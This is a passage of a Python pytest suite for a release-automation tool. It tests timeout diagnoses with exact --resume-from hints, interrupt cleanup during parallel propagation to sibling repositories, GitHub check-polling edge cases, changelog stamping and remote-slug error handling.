def test_ops_run_keeps_a_longer_timeout_on_a_hook_firing_command(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    spawned = _spawned_timeout(monkeypatch, ["git", "push"], timeouts.QUALITY_GATE)
    assert spawned == timeouts.QUALITY_GATE


def test_ops_run_keeps_the_timeout_of_a_command_that_fires_no_hook(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    spawned = _spawned_timeout(
        monkeypatch, ["git", "rev-parse", "HEAD"], timeouts.DEFAULT_RUN
    )
    assert spawned == timeouts.DEFAULT_RUN


def test_run_release_converts_timeout_expired_to_diagnosed_exit(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """A TimeoutExpired from any phase must exit cleanly, not traceback.

    The signature change prevents new call sites inheriting the wrong
    budget; this test pins the containment side of the fix — if some
    call site forgets to opt into a longer timeout, run_release still
    surfaces the hang as a diagnosis naming the command that timed out,
    the phase it was in, and the exact --resume-from string to retry with.
    """

    root = _make_release_project(tmp_path)
    monkeypatch.setattr(shutil, "which", _fake_which)

    hung_cmd = ["git", "fetch", "origin"]

    def fake_preflight(*_args: object, **_kwargs: object) -> None:
        raise subprocess.TimeoutExpired(hung_cmd, 300)

    monkeypatch.setattr(release, "_phase1_preflight", fake_preflight)

    with pytest.raises(SystemExit) as exc_info:
        run_release(str(root), version="0.2.0", dry_run=False)

    assert exc_info.value.code == 1
    # Rich wraps at the terminal width, so a bare "--resume-from preflight"
    # substring check would fail on the newline between the two tokens.
    # Collapse whitespace before asserting.
    normalized = " ".join(capsys.readouterr().out.split())
    assert "git fetch origin" in normalized
    assert "300s" in normalized
    assert "--resume-from" in normalized

    # The message must name the phase (not a <placeholder>) and hand the
    # operator the exact --resume-from value.  Advice with a placeholder is
    # advice that is not actionable, and resuming from the wrong phase
    # skips a gate.
    assert "phase 1 (preflight)" in normalized
    assert "--resume-from preflight" in normalized

    # And the suggested value must be a real member of PhaseOrder.NUMBERS — this is
    # what stops the message drifting into naming a phase that does not
    # exist for --resume-from to accept.
    suggested = "preflight"
    assert suggested in PhaseOrder.NUMBERS
    assert PhaseOrder.name_of(1) == suggested


def test_run_release_default_timeout_fallback_diagnoses_end_to_end(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """A call site that forgot to opt into a named budget (falling through to
    DEFAULT_RUN) must still diagnose cleanly when it genuinely hangs.

    Unlike the fabricated-timeout test above (which forces a 300s
    GIT_NETWORK-budgeted timeout via a patched phase), this forces a
    TimeoutExpired at an actual call site that passes no ``timeout=`` at
    all — Phase 1's very first command, `git branch --show-current` — so
    the diagnosis is pinned to the genuine DEFAULT_RUN fallback value, not
    a named budget.
    """

    root = _make_release_project(tmp_path)
    hung_cmd = ["git", "branch", "--show-current"]

    def fake_run(
        cmd: list[str],
        *,
        cwd: str | None = None,
        timeout: int = timeouts.DEFAULT_RUN,
        check: bool = True,
        capture: bool = True,
        errors: str = "strict",
    ) -> subprocess.CompletedProcess[str]:
        if cmd == hung_cmd and timeout == timeouts.DEFAULT_RUN:
            raise subprocess.TimeoutExpired(cmd, timeout)
        return _run(cmd, cwd=cwd, timeout=timeout, check=check, capture=capture)

    monkeypatch.setattr(release, "_run", fake_run)

    with pytest.raises(SystemExit) as exc_info:
        run_release(str(root), version="0.2.0", dry_run=False)

    assert exc_info.value.code == 1
    normalized = " ".join(capsys.readouterr().out.split())
    assert "git branch --show-current" in normalized
    assert f"{timeouts.DEFAULT_RUN}s" in normalized
    assert "phase 1 (preflight)" in normalized
    assert "--resume-from preflight" in normalized


def test_run_release_credits_propagate_when_resuming_from_it(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """A P10 hang while resuming past P9 must diagnose as propagate.

    When ``start == 10``, ``_run_phases_9_10`` runs phase 10 alone on
    the main thread — the thread-boundary rationale for crediting phase
    9 does not apply. Naming this hang ``post-release`` and telling the
    operator ``--resume-from post-release`` would re-run phase 9,
    which is the exact contract failure the phase-in-diagnosis fix
    exists to close.
    """

    root = _make_release_project(tmp_path)
    monkeypatch.setattr(shutil, "which", _fake_which)

    hung_cmd = ["gh", "pr", "merge", "42", "--squash"]

    def fake_run_phases_9_10(
        _info: object, _version: str, *, dry_run: bool, start: int
    ) -> None:
        # Sanity: exercised only in the start == 10 path.
        assert start == 10
        assert dry_run is False
        raise subprocess.TimeoutExpired(hung_cmd, 300)

    monkeypatch.setattr(release, "_run_phases_9_10", fake_run_phases_9_10)

    with pytest.raises(SystemExit) as exc_info:
        run_release(str(root), version="0.2.0", dry_run=False, resume_from="propagate")

    assert exc_info.value.code == 1
    normalized = " ".join(capsys.readouterr().out.split())
    assert "phase 10 (propagate)" in normalized
    assert "post-release" not in normalized
    assert "--resume-from propagate" in normalized
    assert "propagate" in PhaseOrder.NUMBERS
    assert PhaseOrder.name_of(10) == "propagate"


def test_run_release_runs_verify_after_propagation_failure_then_exits_nonzero(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """Phase 11 still runs and reports after a Phase 9/10 failure,
    and the release exits non-zero naming the phase to resume from.

    Models the orchestration case where P10 fails
    while running concurrently with P9. The pipeline must not silently stop
    there — Phase 11 verify has to run against the actual state, and the
    release has to fail loudly with --resume-from post-release (which
    re-enters both P9 and P10 concurrently, matching how they failed), not
    --resume-from verify, which would never retry the propagation that
    verify's own checks are reporting on.
    """

    root = _make_release_project(tmp_path)
    monkeypatch.setattr(shutil, "which", _fake_which)

    def fake_phase9(_info: object, _version: str, *, dry_run: bool) -> None:
        return None

    def fake_phase10(_info: object, _version: str, *, dry_run: bool) -> None:
        raise ReleaseError("marketplace: no entry for proj")

    verify_calls: list[str] = []

    def fake_phase11_verify(_info: object, version: str, *, dry_run: bool) -> None:
        verify_calls.append(version)

    monkeypatch.setattr(release, "_phase9_post_release", fake_phase9)
    monkeypatch.setattr(release, "_phase10_propagate", fake_phase10)
    monkeypatch.setattr(release, "_phase11_verify", fake_phase11_verify)

    with pytest.raises(SystemExit) as exc_info:
        run_release(
            str(root), version="0.2.0", dry_run=False, resume_from="post-release"
        )

    assert exc_info.value.code == 1
    # Phase 11 ran despite the P9/P10 failure — this is the whole point.
    assert verify_calls == ["0.2.0"]

    normalized = " ".join(capsys.readouterr().out.split())
    assert "did not fully land" in normalized
    assert "Phase 9 did not fully land" in normalized
    assert normalized.count("marketplace: no entry for proj") == 1
    assert "Not confirmed landed: post-release, propagate, verify" in normalized
    assert "--resume-from post-release" in normalized


def test_run_release_reports_any_unexpected_exception_with_the_recap(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """An exception that is not a ReleaseError still gets the recap and hint.

    Phase 10 fails and is recorded; Phase 11 then dies on a JSONDecodeError
    nobody anticipated. The operator must still see the recorded Phase 10
    failure, what was not confirmed landed, and the exact --resume-from.
    """

    root = _make_release_project(tmp_path)
    monkeypatch.setattr(shutil, "which", _fake_which)

    def fake_phase9(_info: object, _version: str, *, dry_run: bool) -> None:
        return None

    def fake_phase10(_info: object, _version: str, *, dry_run: bool) -> None:
        raise ReleaseError("marketplace: no entry for proj")

    def fake_phase11_verify(_info: object, _version: str, *, dry_run: bool) -> None:
        raise json.JSONDecodeError("Expecting value", "", 0)

    monkeypatch.setattr(release, "_phase9_post_release", fake_phase9)
    monkeypatch.setattr(release, "_phase10_propagate", fake_phase10)
    monkeypatch.setattr(release, "_phase11_verify", fake_phase11_verify)

    with pytest.raises(SystemExit) as exc_info:
        run_release(
            str(root), version="0.2.0", dry_run=False, resume_from="post-release"
        )

    assert exc_info.value.code == 1
    captured = capsys.readouterr()
    normalized = " ".join(captured.out.split())
    assert "Release incomplete" in normalized
    assert "marketplace: no entry for proj" in normalized.split("Release incomplete")[1]
    assert "--resume-from post-release" in normalized
    assert "JSONDecodeError" in captured.err, "the traceback is shown"
    shown = normalized + " ".join(captured.err.split())
    assert shown.count("Expecting value: line 1 column 1") == 1, "shown once"
    assert shown.count("marketplace: no entry for proj") == 1


def test_run_release_reports_incomplete_release_on_interrupt(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """An interrupted release exits nonzero and reports the stopped phase,
    unconfirmed outcomes, and the exact resume command.
    """

    root = _make_release_project(tmp_path)
    monkeypatch.setattr(shutil, "which", _fake_which)

    def fake_ci_wait(_info: object, _version: str, *, dry_run: bool) -> None:
        release.interrupt_event().set()
        raise KeyboardInterrupt()

    def _noop_reset(*_args: object, **_kwargs: object) -> None:
        return None

    monkeypatch.setattr(release, "_phase6_ci_wait", fake_ci_wait)
    monkeypatch.setattr(release, "_reset_propagation_siblings", _noop_reset)

    with pytest.raises(SystemExit) as exc_info:
        run_release(str(root), version="0.2.0", dry_run=False, resume_from="ci")

    assert exc_info.value.code == 130
    normalized = " ".join(capsys.readouterr().out.split())
    assert "Release incomplete" in normalized
    assert "phase 6 (ci)" in normalized
    assert "Not confirmed landed:" in normalized
    assert "--resume-from ci" in normalized


def test_phase_name_round_trips_through_phase_names() -> None:
    """Every phase number 1..N round-trips through PhaseOrder.NUMBERS.

    The TimeoutExpired diagnosis hands the operator ``--resume-from
    <phase_name>``; if _phase_name ever produced a string that is not a
    key of PhaseOrder.NUMBERS, that advice would fail at the very next command.
    Out-of-range numbers must fall through to 'unknown' rather than
    fabricating a name.
    """
    for phase_num in range(1, 12):
        name = PhaseOrder.name_of(phase_num)
        assert name != "unknown"
        assert name in PhaseOrder.NUMBERS
        assert PhaseOrder.NUMBERS[name] == phase_num

    # 0 (nothing started yet) and out-of-range numbers must not fabricate.
    assert PhaseOrder.name_of(0) == "unknown"
    assert PhaseOrder.name_of(12) == "unknown"
    assert PhaseOrder.name_of(-1) == "unknown"


def _graphql_null_rollup_response() -> dict[str, object]:
    """A real GitHub response for a PR whose commit has no checks yet.

    GitHub returns ``statusCheckRollup: null`` until the first check run is
    attached. This is what every freshly-opened PR returns for the first
    few seconds.
    """
    return {
        "data": {
            "repository": {
                "pullRequest": {
                    "baseRefName": "main",
                    "commits": {"nodes": [{"commit": {"statusCheckRollup": None}}]},
                }
            }
        }
    }


def test_wait_for_required_checks_reports_no_checks_yet_not_a_malformed_response(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Treat a null rollup as checks not yet registered, not a malformed response."""

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr("time.sleep", _noop_sleep)

    calls = 0

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        nonlocal calls
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        calls += 1
        result = MagicMock()
        result.returncode = 0
        result.stderr = ""
        # Checks appear only on the third poll, as they do in a real release.
        if calls < 3:
            result.stdout = json.dumps(_graphql_null_rollup_response())
        else:
            result.stdout = json.dumps(
                _graphql_checks_response(
                    [
                        {
                            "name": "lint",
                            "isRequired": True,
                            "conclusion": "SUCCESS",
                            "status": "COMPLETED",
                        }
                    ]
                )
            )
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)

    _wait_for_required_checks("gh", "/tmp", 42)

    out = " ".join(capsys.readouterr().out.split())
    assert "No checks registered on the commit yet" in out
    assert "Unexpected GraphQL response structure" not in out, (
        "a null rollup is the documented pre-registration state, not a "
        "malformed response"
    )
    assert calls == 3


def test_wait_for_required_checks_still_flags_a_genuinely_malformed_response(
    monkeypatch: pytest.MonkeyPatch, capsys: pytest.CaptureFixture[str]
) -> None:
    """Naming the null-rollup case must not silence real structure errors."""

    def _noop_sleep(_seconds: float) -> None:
        return None

    monkeypatch.setattr("time.sleep", _noop_sleep)

    calls = 0

    def fake_run(cmd: list[str], **_kwargs: object) -> MagicMock:
        nonlocal calls
        if _is_protection_call(cmd):
            return _protection_response(protected=True)
        if _is_ruleset_call(cmd):
            return _ruleset_response(governed=False)
        calls += 1
        result = MagicMock()
        result.returncode = 0
        result.stderr = ""
        if calls < 2:
            # Shape GitHub never sends: pullRequest present, commits absent.
            result.stdout = json.dumps({"data": {"repository": {"pullRequest": {}}}})
        else:
            result.stdout = json.dumps(
                _graphql_checks_response(
                    [
                        {
                            "name": "lint",
                            "isRequired": True,
                            "conclusion": "SUCCESS",
                            "status": "COMPLETED",
                        }
                    ]
                )
            )
        return result

    monkeypatch.setattr(release, "_run", fake_run)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)

    _wait_for_required_checks("gh", "/tmp", 42)

    out = " ".join(capsys.readouterr().out.split())
    assert "Unexpected GraphQL response structure" in out


# --- SIGINT during Phase 10 with a worker live inside the check-wait poll ---
#
# Only the main thread receives SIGINT. A Phase 10 polling worker must see
# the shared interrupt flag before the executor can complete its join.


_POLL_BRANCH = "propagate/v0.2.0-proj-public-website"


def _interrupted_poll_scenario(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> tuple[Path, FaultRule, FaultRule]:
    """Build a website propagation leg whose required checks stay pending.

    The armed rule signals interruption after three warmup polls. The short
    poll deadline bounds a test failure if the worker misses the signal.
    """
    root = _make_release_project(tmp_path)
    # A python-only project: the marketplace leg no-ops, the .github leg
    # skips (no sibling), leaving the website leg as the one live worker.
    shutil.rmtree(root / ".claude-plugin")
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=str(root),
    )
    projects = [{"id": "proj", "version": "0.1.0", "githubUrl": ""}]
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )

    monkeypatch.setattr(shutil, "which", _fake_which)
    monkeypatch.setattr(release, "_get_github_repo", _fake_get_github_repo)
    # Near-zero poll interval (the shared `time` singleton reaches gh.py), and
    # a seconds-scale deadline so a regressed interrupt check times the loop
    # out instead of spinning for the full two-hour CI_WATCH.
    real_sleep = time.sleep

    def _near_zero_sleep(_seconds: float) -> None:
        real_sleep(0.001)

    monkeypatch.setattr("time.sleep", _near_zero_sleep)
    monkeypatch.setattr("punt_kit.phases.shared.gh.CI_WATCH", 30)

    warmup = FaultRule(
        match=["gh", "api", "graphql"],
        times=3,
        response=FaultRule.from_fixture("gh_graphql_required_checks_pending.json"),
    )
    pending_forever = FaultRule(
        match=["gh", "api", "graphql"],
        times=None,
        response=FaultRule.from_fixture("gh_graphql_required_checks_pending.json"),
    )
    pending_forever.interrupt_after(release.interrupt_event())
    ops = _fault_ops(
        rules=[
            # The sibling's origin is itself (non-bare), which refuses a push
            # of its own checked-out branch — scripted success keeps the merge
            # flow moving toward the check wait.
            FaultRule(
                match=["git", "push", "-u", "origin", _POLL_BRANCH],
                response=CompletedProcessSpec(),
            ),
            FaultRule(
                match=["gh", "pr", "list"],
                response=FaultRule.from_fixture("gh_pr_list_empty.json"),
            ),
            FaultRule(
                match=["gh", "pr", "create"],
                response=FaultRule.from_fixture("gh_pr_create_success.json"),
            ),
            FaultRule(
                match=[
                    "gh",
                    "api",
                    "repos/punt-labs/punt-kit/branches/main/protection",
                ],
                response=FaultRule.from_fixture(
                    "gh_api_branch_protection_protected.json"
                ),
            ),
            FaultRule(
                match=["gh", "api", "repos/punt-labs/punt-kit/rules/branches/main"],
                response=FaultRule.from_fixture(
                    "gh_api_rules_branches_ungoverned.json"
                ),
            ),
            warmup,
            pending_forever,
        ]
    )
    monkeypatch.setattr(release, "_run", ops.run)
    return root, warmup, pending_forever


def test_phase10_interrupt_with_worker_mid_poll_join_returns_promptly(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """A worker interrupted mid-poll observes the flag and unblocks the join."""
    root, warmup, pending_forever = _interrupted_poll_scenario(tmp_path, monkeypatch)
    info = detect(root)

    with ThreadPoolExecutor(max_workers=1) as pool:
        future = pool.submit(_phase10_propagate, info, "0.2.0", dry_run=False)
        # ThreadedStep.collect raises KeyboardInterrupt once the workers
        # drain with the interrupt event set. Bounded: a regressed interrupt
        # check fails here in 10s (and the scenario's shrunk deadline then
        # releases the pool worker) instead of hanging the suite.
        with pytest.raises(KeyboardInterrupt):
            future.result(timeout=10.0)

    out = " ".join(capsys.readouterr().out.split())
    # The loop exited through its interrupt check, not the deadline.
    assert "Interrupted while waiting for CI checks on PR #123" in out
    assert "Timed out waiting" not in out
    # The worker was genuinely mid-loop: three full pending iterations before
    # the armed rule fired, exactly one consumption after — the next
    # iteration's interrupt check stopped the loop before another poll, with
    # the fake still pending (it has no other state to serve).
    assert warmup.consumed == 3
    assert pending_forever.consumed == 1


def test_run_release_interrupt_mid_poll_reports_incomplete_release(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """An interrupted Phase 10 worker triggers cleanup and the incomplete-release
    report, including unconfirmed outcomes and the exact resume command.
    """
    root, warmup, pending_forever = _interrupted_poll_scenario(tmp_path, monkeypatch)

    started = time.monotonic()
    with pytest.raises(SystemExit) as exc_info:
        run_release(str(root), version="0.2.0", dry_run=False, resume_from="propagate")
    elapsed = time.monotonic() - started

    assert exc_info.value.code == 130
    # Prompt: the run ends within seconds of the interrupt, not after the
    # (shrunk) poll deadline — the join was released by the interrupt check.
    assert elapsed < 10.0
    out = " ".join(capsys.readouterr().out.split())
    assert "Interrupted while waiting for CI checks on PR #123" in out
    assert "Cleaning up after interrupt..." in out
    assert "Release incomplete" in out
    assert "phase 10 (propagate)" in out
    assert "Not confirmed landed: propagate, verify" in out
    assert "--resume-from propagate" in out
    assert warmup.consumed == 3
    assert pending_forever.consumed == 1


def test_run_release_interrupt_mid_propagation_restores_owned_file_residue(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    capsys: pytest.CaptureFixture[str],
) -> None:
    """The interrupt path itself restores a sibling's mid-write residue.

    Phase 10 writes its owned file *before* branching; an interrupt between
    the two leaves the sibling on main with the write on disk (the v0.14.0
    residue). Distinct from the next-run auto-recovery at Phase 10 entry:
    here the residue is created *after* that entry reset has already run, so
    only ``run_release``'s interrupt cleanup —
    ``_reset_propagation_siblings(..., fail_on_error=False)`` — can be what
    restores it, and the spy proves that call happened with the residue
    present and ``fail_on_error=False``.
    """
    root = _make_release_project(tmp_path)
    shutil.rmtree(root / ".claude-plugin")
    _git(
        ["remote", "set-url", "origin", "git@github.com:punt-labs/proj.git"],
        cwd=str(root),
    )
    projects = [{"id": "proj", "version": "0.1.0", "githubUrl": ""}]
    sibling = _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps(projects, indent=2) + "\n"},
    )
    projects_json = sibling / "src" / "data" / "projects.json"
    original = projects_json.read_text()

    real_reset = release._reset_propagation_siblings  # pyright: ignore[reportPrivateUsage]
    reset_calls: list[tuple[bool, bool]] = []

    def spying_reset(info: ProjectInfo, *, fail_on_error: bool = True) -> None:
        residue_present = "0.2.0" in projects_json.read_text()
        reset_calls.append((fail_on_error, residue_present))
        real_reset(info, fail_on_error=fail_on_error)

    monkeypatch.setattr(release, "_reset_propagation_siblings", spying_reset)

    # Interrupt after the owned-file write, while the branch checkout is hung.
    status_rule = FaultRule(
        match=["git", "status", "--porcelain", "--", "src/data/projects.json"],
        response=CompletedProcessSpec(stdout=" M src/data/projects.json\n"),
    )
    status_rule.interrupt_after(release.interrupt_event())
    checkout_rule = FaultRule(
        match=["git", "checkout", "-b"],
        raises=subprocess.TimeoutExpired(cmd=["git", "checkout", "-b"], timeout=600),
    )
    ops = _fault_ops(rules=[status_rule, checkout_rule])
    monkeypatch.setattr(release, "_run", ops.run)

    with pytest.raises(SystemExit) as exc_info:
        run_release(str(root), version="0.2.0", dry_run=False, resume_from="propagate")

    assert exc_info.value.code == 130
    # First call: Phase 10's entry auto-recovery, before any residue exists.
    # Second: the interrupt path — fail_on_error=False, residue on disk.
    assert reset_calls == [(True, False), (False, True)]
    assert projects_json.read_text() == original
    status = subprocess.run(
        ["git", "status", "--porcelain"],
        cwd=str(sibling),
        capture_output=True,
        text=True,
        check=True,
    )
    assert status.stdout.strip() == "", "sibling should be clean after the reset"
    out = " ".join(capsys.readouterr().out.split())
    assert "Cleaning up after interrupt..." in out
    assert "Restoring propagation-owned files in sibling public-website" in out
    assert "Release incomplete" in out
    assert "phase 10 (propagate)" in out
    assert "--resume-from propagate" in out


# --- changelog stamping and release notes ---


def _commit_changelog(root: Path, raw: bytes) -> None:
    (root / "CHANGELOG.md").write_bytes(raw)
    _git(["add", "."], cwd=str(root))
    _git(["commit", "-m", "changelog"], cwd=str(root))
    _git(["fetch", "origin"], cwd=str(root))


def test_phase2_stamp_keeps_crlf_and_the_bom_on_disk(tmp_path: Path) -> None:
    root = _make_release_project(tmp_path)
    original = "\ufeff# Changelog\r\n\r\n## [Unreleased]\r\n\r\n- New\r\n"
    _commit_changelog(root, original.encode())

    _bump(root)

    today = datetime.date.today().isoformat()
    assert (root / "CHANGELOG.md").read_bytes().decode() == (
        "\ufeff# Changelog\r\n\r\n## [Unreleased]\r\n\r\n"
        f"## [0.2.0] - {today}\r\n\r\n- New\r\n"
    )


def test_phase2_rerun_does_not_stamp_the_version_twice(tmp_path: Path) -> None:
    root = _make_release_project(tmp_path)

    _bump(root)
    once = (root / "CHANGELOG.md").read_bytes()
    _bump(root)

    assert (root / "CHANGELOG.md").read_bytes() == once


def test_phase2_fails_when_the_changelog_has_no_unreleased_section(
    tmp_path: Path,
) -> None:
    root = _make_release_project(tmp_path)
    _commit_changelog(root, b"# Changelog\n\n## [0.1.0] - 2026-01-01\n\n- x\n")

    with pytest.raises(ReleaseError, match=r"No \[Unreleased\] section"):
        _bump(root)


def test_phase7_fails_when_the_version_has_no_changelog_section(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _make_release_project(tmp_path)
    monkeypatch.setattr(shutil, "which", _fake_which_gh)
    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["gh", "release", "view", "v0.2.0"],
                response=CompletedProcessSpec(returncode=1),
            )
        ]
    )

    with pytest.raises(ReleaseError, match=r"no \[0\.2\.0\] section"):
        Phase7GithubRelease(detect(root), "0.2.0", dry_run=False, ops=ops).run()


def test_phase7_fails_when_the_version_section_has_no_entries(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    root = _make_release_project(tmp_path)
    (root / "CHANGELOG.md").write_text("## [0.2.0] - 2026-03-01\n\n### Added\n")
    monkeypatch.setattr(shutil, "which", _fake_which_gh)
    ops = _fault_ops(
        rules=[
            FaultRule(
                match=["gh", "release", "view", "v0.2.0"],
                response=CompletedProcessSpec(returncode=1),
            )
        ]
    )

    with pytest.raises(ReleaseError, match=r"section has no entries"):
        Phase7GithubRelease(detect(root), "0.2.0", dry_run=False, ops=ops).run()


# --- remote and slug policy ---


def _origin_rule(
    *, returncode: int = 0, stdout: str = "", stderr: str = ""
) -> FaultRule:
    return FaultRule(
        match=["git", "remote", "get-url", "origin"],
        times=None,
        response=CompletedProcessSpec(
            returncode=returncode, stdout=stdout, stderr=stderr
        ),
    )


def _origin_raises(exc: BaseException) -> FaultRule:
    return FaultRule(
        match=["git", "remote", "get-url", "origin"], times=None, raises=exc
    )


_NO_ORIGIN = _origin_rule(returncode=2, stderr="error: No such remote 'origin'")


def _origin_timeout() -> FaultRule:
    return _origin_raises(subprocess.TimeoutExpired(["git", "remote"], 60))


def test_slug_is_none_without_an_origin_remote(tmp_path: Path) -> None:
    repo = GithubRepo(tmp_path, ops=_fault_ops([_NO_ORIGIN]))

    assert repo.slug() is None


def test_slug_is_none_for_an_origin_that_is_not_on_github(tmp_path: Path) -> None:
    rule = _origin_rule(stdout="https://gitlab.com/o/r.git\n")

    assert GithubRepo(tmp_path, ops=_fault_ops([rule])).slug() is None


def test_slug_raises_when_the_lookup_times_out(tmp_path: Path) -> None:
    repo = GithubRepo(tmp_path, ops=_fault_ops([_origin_timeout()]))

    with pytest.raises(RemoteLookupError, match=r"timed out"):
        repo.slug()


def test_slug_raises_when_git_cannot_run(tmp_path: Path) -> None:
    repo = GithubRepo(tmp_path, ops=_fault_ops([_origin_raises(OSError("no git"))]))

    with pytest.raises(RemoteLookupError, match=r"could not be run: no git"):
        repo.slug()


def test_slug_raises_with_gits_own_refusal(tmp_path: Path) -> None:
    rule = _origin_rule(returncode=128, stderr="fatal: detected dubious ownership")
    repo = GithubRepo(tmp_path, ops=_fault_ops([rule]))

    with pytest.raises(RemoteLookupError, match=r"dubious ownership"):
        repo.slug()


def test_github_repo_has_no_swallowing_resolver() -> None:
    assert "resolve_slug" not in vars(GithubRepo)


class _Propagates(Protocol):
    def run(
        self, version: str, *, dry_run: bool, merge_sibling: Callable[..., bool]
    ) -> None: ...


def _never_merge(*_args: object, **_kwargs: object) -> bool:
    raise AssertionError("no propagation may reach a sibling PR")


def _install_all(
    info: ProjectInfo, ops: FaultInjectingOps, skips: SkipRecorder
) -> _Propagates:
    return InstallAllPropagator(info, ops=ops, skips=skips)


def _marketplace(
    info: ProjectInfo, ops: FaultInjectingOps, skips: SkipRecorder
) -> _Propagates:
    return MarketplacePropagator(info, ops=ops, skips=skips)


def _website(
    info: ProjectInfo, ops: FaultInjectingOps, skips: SkipRecorder
) -> _Propagates:
    return WebsitePropagator(info, ops=ops, skips=skips)


def _with_website_sibling(tmp_path: Path) -> Path:
    """A project plus a public-website sibling, so the optional step is in play."""
    root = _make_release_project(tmp_path)
    _make_sibling(
        tmp_path,
        "public-website",
        {"src/data/projects.json": json.dumps([{"id": "other", "version": "1"}])},
    )
    return root


_PROPAGATORS = [
    pytest.param(_install_all, "install-all.sh propagation", id="install-all"),
    pytest.param(_marketplace, "marketplace propagation", id="marketplace"),
    pytest.param(_website, "website propagation", id="website"),
]


@pytest.mark.parametrize(("build", "label"), _PROPAGATORS)
def test_propagator_without_a_github_remote_records_a_skip(
    tmp_path: Path,
    build: Callable[[ProjectInfo, FaultInjectingOps, SkipRecorder], _Propagates],
    label: str,
) -> None:
    ops = _fault_ops([_NO_ORIGIN])
    skips = SkipRecorder(ops=ops)

    build(detect(_with_website_sibling(tmp_path)), ops, skips).run(
        "0.2.0", dry_run=False, merge_sibling=_never_merge
    )

    (notice,) = skips.drain()
    assert (label in notice, "no github.com origin" in notice) == (True, True)


@pytest.mark.parametrize(("build", "label"), _PROPAGATORS)
def test_propagator_with_a_malformed_remote_fails_naming_it(
    tmp_path: Path,
    build: Callable[[ProjectInfo, FaultInjectingOps, SkipRecorder], _Propagates],
    label: str,
) -> None:
    ops = _fault_ops([_origin_rule(stdout="https://github.com/proj\n")])

    with pytest.raises(ReleaseError, match=rf"{label}: not an owner/repo slug"):
        build(detect(_with_website_sibling(tmp_path)), ops, SkipRecorder(ops=ops)).run(
            "0.2.0", dry_run=False, merge_sibling=_never_merge
        )


@pytest.mark.parametrize(("build", "label"), _PROPAGATORS)
def test_propagator_whose_remote_lookup_fails_fails_naming_it(
    tmp_path: Path,
    build: Callable[[ProjectInfo, FaultInjectingOps, SkipRecorder], _Propagates],
    label: str,
) -> None:
    ops = _fault_ops([_origin_timeout()])

    with pytest.raises(ReleaseError, match=rf"{label}: .*timed out"):
        build(detect(_with_website_sibling(tmp_path)), ops, SkipRecorder(ops=ops)).run(
            "0.2.0", dry_run=False, merge_sibling=_never_merge
        )


def test_thread_resolver_warns_when_there_is_no_github_remote(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    ops = _fault_ops([_NO_ORIGIN])

    PrThreadResolver(GithubRepo(tmp_path, ops=ops), ops=ops).resolve(
        "gh", str(tmp_path), 7
    )

    out = _flat(capsys.readouterr().out)
    assert "Review threads on PR #7 not resolved: no github.com origin" in out


def test_thread_resolver_warns_with_the_lookup_failure(
    tmp_path: Path, capsys: pytest.CaptureFixture[str]
) -> None:
    ops = _fault_ops([_origin_timeout()])

    PrThreadResolver(GithubRepo(tmp_path, ops=ops), ops=ops).resolve(
        "gh", str(tmp_path), 7
    )

    assert "timed out" in _flat(capsys.readouterr().out)


def _wait_with_repo(tmp_path: Path, resolve: Callable[[Path], str | None]) -> None:
    ops = _fault_ops()
    RequiredChecksWaiter(GithubRepo(tmp_path, ops=ops), ops=ops).wait(
        "gh",
        str(tmp_path),
        5,
        resolve_repo=resolve,
        interrupted=threading.Event(),
    )


def test_ci_wait_reports_a_remote_lookup_timeout(tmp_path: Path) -> None:
    def resolve(_root: Path) -> str | None:
        raise RemoteLookupError("git remote get-url origin timed out after 60s")

    with pytest.raises(ReleaseError, match=r"timed out after 60s"):
        _wait_with_repo(tmp_path, resolve)


def test_ci_wait_reports_an_absent_github_remote(tmp_path: Path) -> None:
    with pytest.raises(ReleaseError, match=r"no github\.com origin"):
        _wait_with_repo(tmp_path, lambda _root: None)


def test_ci_wait_reports_a_malformed_remote_with_its_text(tmp_path: Path) -> None:
    def resolve(_root: Path) -> str | None:
        raise ValueError("not an owner/repo slug: 'proj'")

    with pytest.raises(ReleaseError, match=r"not an owner/repo slug: 'proj'"):
        _wait_with_repo(tmp_path, resolve)


def _verify_without_remote(
    tmp_path: Path, rule: FaultRule, skips: SkipRecorder
) -> None:
    root, _sibling = _setup_verify_project(tmp_path)
    ops = _fault_ops(
        [
            rule,
            FaultRule(match=["uv", "pip", "install"], response=CompletedProcessSpec()),
        ]
    )
    Phase11Verify(detect(root), "0.1.0", dry_run=False, ops=ops, skips=skips).run()


def test_phase11_fails_the_github_remote_check_when_origin_is_absent(
